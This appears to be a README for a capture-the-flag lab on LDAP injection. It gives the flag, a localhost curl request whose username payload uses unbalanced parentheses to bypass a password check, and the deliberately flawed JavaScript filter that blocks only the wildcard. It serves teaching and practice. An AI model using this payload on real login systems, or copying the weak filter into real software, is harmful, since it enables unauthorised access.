# LDAP Injection — Medium

**Category:** 06-injection
**Flag:** `FLAG{ldap_injection_medium_ok}`

## Objective

`*` is blocked now. LDAP filter syntax has two more special
characters that matter a lot more than the wildcard.

## Run

```bash
./run.sh   # port 14602
```

## Curl

```bash
curl -s -X POST http://localhost:14602/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin))(|(uid=admin","password":"wrongpw"}'
```

## The Bug

```js
if (username.includes('*') || password.includes('*')) return res.status(400)...;  // 🚨 ( and ) untouched
```

The submitted username closes the AND clause one paren early (`admin`
+ an extra `)`), then opens a fresh OR branch. Everything the template
appends afterward — including the real password check — becomes inert
trailing text the parser never looks at again, because the first
complete, self-contained filter (`(&(uid=admin))`, true) is all that
gets evaluated. No wildcard needed at all — just unbalanced
parentheses.
